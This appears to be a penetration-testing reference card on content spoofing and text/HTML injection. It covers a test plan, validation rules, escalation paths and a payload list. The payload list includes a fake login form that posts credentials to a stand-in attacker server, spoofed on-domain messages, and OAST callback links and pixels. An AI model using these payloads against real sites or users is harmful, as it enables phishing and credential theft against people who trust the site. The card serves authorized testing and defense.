# Content spoofing (text & HTML injection)

`pentesting-web/content-spoofing-text-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/content-spoofing-text-injection.md)

> An attacker makes a trusted site (or an email it sends) display attacker-chosen text/HTML without JavaScript execution, enabling phishing, fake login forms and markup-based data theft.

## Fire when you see (fingerprints)
- Pages where a message comes from a parameter not a fixed list: ?error=, ?msg=, 404 pages echoing path, status/search pages printing the query in a sentence
- URL params/path segments rendered as a sentence
- User-controlled fields copied into service-sent emails: display name, first/last name, organization, team, workspace, project, invitation message, comment, ticket title, file name
- < and > returned unencoded in reflected output


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find a message rendered from a param not a fixed list (?error=, ?msg=, 404 echoing path, search page printing the query in a sentence) OR a user-controlled field copied into a service-sent email (display name, org/team, gift message, review, order note) · *expect:* attacker string appears verbatim inside a trusted-looking site sentence or email body · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] two controlled accounts (A attacker, B victim) + a tester inbox YOU own for email cases; proxy on; capture clean baseline of each reflecting request / triggered email.

**P1 · Surface mapping**
- [P1.1] reflected-in-page params: product search ?query=, ?error=/?msg=, 404 path echo, filter/sort/currency labels printed inside a sentence — one line per echoing page.
- [P1.2] stored fields shown to other users: profile display name, review/comment body, wishlist/list name, gift message.
- [P1.3] fields copied into service-sent emails: display/first/last name, gift-recipient message, order note, support-ticket title, filename — map which email each triggers.

**P2 · Detection probes**
- [P2.1] *trigger:* param shown as a sentence · *do:* replace with a long realistic message (fake support phone + fake domain + urgent instruction) · *expect:* renders fully, reads like a genuine site notice, not visibly flagged as user input · *→* pass: P3 (text injection) · fail: truncated / clearly quoted as user input → harmless per Bypasses, next.
- [P2.2] *trigger:* same sink · *do:* inject the `<u>`/`<img OAST>` markers from Payloads · *expect:* `<` `>` returned unencoded; underline renders / OAST pixel hit · *→* pass: HTML injection, P3 then P4.2 · fail: entities encoded → text-injection track only.
- [P2.3] *trigger:* email field · *do:* set field to the `<a>`/`<u>`/`<img OAST>` markers (Payloads), trigger the email to your own tester inbox · *expect:* in a real client + raw source the markup renders (live link/underline) or the OAST image request lands · *→* pass: P4.3 · fail: template-encoded, next field.

**P3 · Confirmation**
- [P3.1] *do:* baseline request/email with a benign token vs one identical request/email with the marker — diff rendered output · *expect:* only the marker flips inert→rendered (link clickable / pixel fires), proving the trusted site or email itself renders attacker content · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* craft a believable on-domain phishing sentence (fake "account locked — call X" on a login/payment/settings page) · *expect:* the trusted page shows the attacker message verbatim · *→* P5. Floor: screenshot the primitive only — never distribute or send to real users.
- [P4.2] *do:* inject the fake login form posting to your OAST (form markup in Payloads) on the trusted origin · *expect:* form renders on-domain; a self-submitted test credential reaches your server · *→* P5. Floor: "victim" is your own account B; one capture proves it.
- [P4.3] *do:* land the controlled link/markup in a service email · *expect:* trusted-sender email carries attacker-chosen link/content · *→* P5. Floor: recipient is your tester inbox only; never mail third parties.

**P5 · Escalation & chaining**
- [P5.1] markup lands but scriptless → dangling-markup to steal CSRF tokens / page secrets (Related: dangling-markup-html-scriptless-injection) — pivot condition: an injectable attribute / unterminated tag sits before a secret.
- [P5.2] injected form under strict CSP → abuse password autofill via form-action (Related: csp-bypass form-action) — pivot condition: browser autofill populates the on-domain injected form.
- [P5.3] any payload executes JS → abandon content-spoofing, pivot to XSS (Related: xss) for the higher ceiling.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline + marker request/response (raw), rendered screenshot on the real domain with URL bar visible, email raw source + client render + OAST hit log. Run the 8-gate. Severity = demonstrated ceiling: content-spoofing alone = phishing/Low; raise only if dangling-markup token theft or an autofill capture is actually shown.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card's results and engagement memory (e.g. "display name HTML-encoded in all emails — refuted" is first-class).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** HTML-injection sub-case — a clean-context validator replays the injected `<img src=OAST>`/`<a href=OAST>` into the sink (a reflected page, or a service-sent email to the operator's OWN inbox) and observes the unique-token OOB image/link request arrive from the rendering context, proving `<`/`>` were interpreted as markup (not entity-encoded) on the trusted origin or inside the service's own email. Text-injection sub-case (no markup) — the attacker string renders verbatim inside a trusted-origin sentence / email body, diffed against a benign-token baseline; "reads as genuine" is not programmatic, so that sub-case is judge-confirmed. No JS execution is ever part of the signal (if JS runs it is XSS, a different card).
- **Success shapes:** reflected-in-page (`?error=`/`?msg=`, 404 path echo, search-query-in-a-sentence) shows the string verbatim and unflagged · HTML-body markup interpreted (`<u>` underline renders · `<img>`/`<a>` OAST token lands) · service-sent email (invite/share/receipt/ticket/display-name) carries the live link or OAST pixel in BOTH a real client render and the raw source. Reject (true negative): `<`/`>` entity-encoded in every sink AND the reflected text clearly quoted/marked as user input.
- **Benign proof (floor):** one OAST token or one rendered marker; email recipient = your own tester inbox only; screenshot the primitive on the real domain with the URL bar visible, then STOP — never send to a real user, never distribute the spoofed page/mail.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: content-/text-spoofing alone = phishing-only, Low; raise only when markup is actually leveraged — dangling-markup CSRF-token/secret theft or an autofill credential capture demonstrated on your own account B (Medium+), never from the spoof alone.
- **Fallback:** HTML-injection sub-case = clean deterministic oracle (OAST image/link request = markup rendered unencoded); text-injection (scriptless phishing) has no clean oracle → LLM-judge on the raw rendered page/email + request only, flagged judge-confirmed.

**Dedup:** per-input · key = each distinct sink {reflected-param route-template | stored field shown to others | service-email template} that renders attacker content = its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Find every parameter/path segment shown as a sentence; replace with a long realistic message (phone, fake domain, urgent instruction) and check it renders fully and looks like a real site message
- If < and > come back unencoded, switch to HTML injection
- For emails: set target fields to marker HTML, trigger each email to a tester inbox, inspect received mail in a real client and raw source — vulnerable if markup renders (underline, link, OAST image request)


## Exploitation
- Text injection: application encodes correctly but still displays attacker text from URL/stored field (phishing primitive)
- HTML injection: inject links, images, styled text and a fake login form posting to attacker server on the trusted domain
- Email HTML/link injection: unencoded org/display name etc. inserted into service email templates lets attacker control part of a trusted email to any recipient


## Escalation
- If JavaScript runs -> XSS instead
- If markup is possible -> dangling-markup / scriptless injection to steal CSRF tokens
- Injected form abuses password autofill even under strict CSP (form-action)
- Impact grows on sensitive pages (login/payment/settings), when stored and shown to many users, or when service-sent to arbitrary emails


## Bypasses
- Reflected text that is escaped AND clearly marked as user input (as in many error messages) may be harmless — distinguish from exploitable context


## Payloads
```
http://vulnerablesite/suggestions.php?stockid=123&stockrecommendation=We+Really+Recommend+You+Sell+This+Stock+Now
?name=<h3>Please Enter Your Username and Password to Proceed:</h3><form method=POST action=http://attackerserver/login.php>...<input type=password name=password>...</form>
<a href="https://OAST.example/x">Click here to accept</a>
<u>evil.com</u>
<img src="https://OAST.example/pixel.png">
```


## Tools
- OAST/Burp Collaborator (image-pixel callback confirmation)


## Notes
- Content spoofing alone executes no JavaScript — impact is phishing/social-engineering unless escalated
- OpenObserve GHSA-3jpx-57gj-w458: HTML injection in organization invitation emails is a real-world example


## Related
- pentesting-web/xss-cross-site-scripting/README
- pentesting-web/dangling-markup-html-scriptless-injection/README
- pentesting-web/content-security-policy-csp-bypass (form-action)
- pentesting-web/email-injections (CRLF/SMTP header injection is a distinct issue)
